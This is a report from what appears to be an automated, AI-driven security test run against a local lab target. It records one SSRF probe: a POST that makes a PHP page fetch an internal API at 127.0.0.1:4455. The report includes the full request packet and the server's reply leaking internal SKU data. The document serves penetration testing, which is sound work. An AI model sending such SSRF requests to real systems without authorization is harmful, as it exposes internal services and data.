# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: ssrf_probe_sku_transfer
- **Call ID**: 3EcemlvE0FpDGxix14XIFtClU9G

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/sku_transfer
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (298 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 48
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer
[info] remote 127.0.0.1:8081 is open
[info] dns: 490ns, connect: 298.26µs, server: 22.366829ms, total: 23.651929ms
[info] response: HTTP/1.1 200 OK (body size: 794)
[info] request packet [size:298] saved to /home/djx/yakit-projects/temp/http-request-1147936261.txt
[info] response packet [size:992] saved to /home/djx/yakit-projects/temp/http-response-772178459.txt
[info] response packet (992 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:27:26 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 794

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_transfer" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"success","data":[{"sku":"TRF123","description":"Transferred Item 1","quantity":12},{"sku":"TRF456","description":"Transferred Item 2","quantity":2},{"sku":"TRF789","description":"Transferred Item 3","quantity":28}]}
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
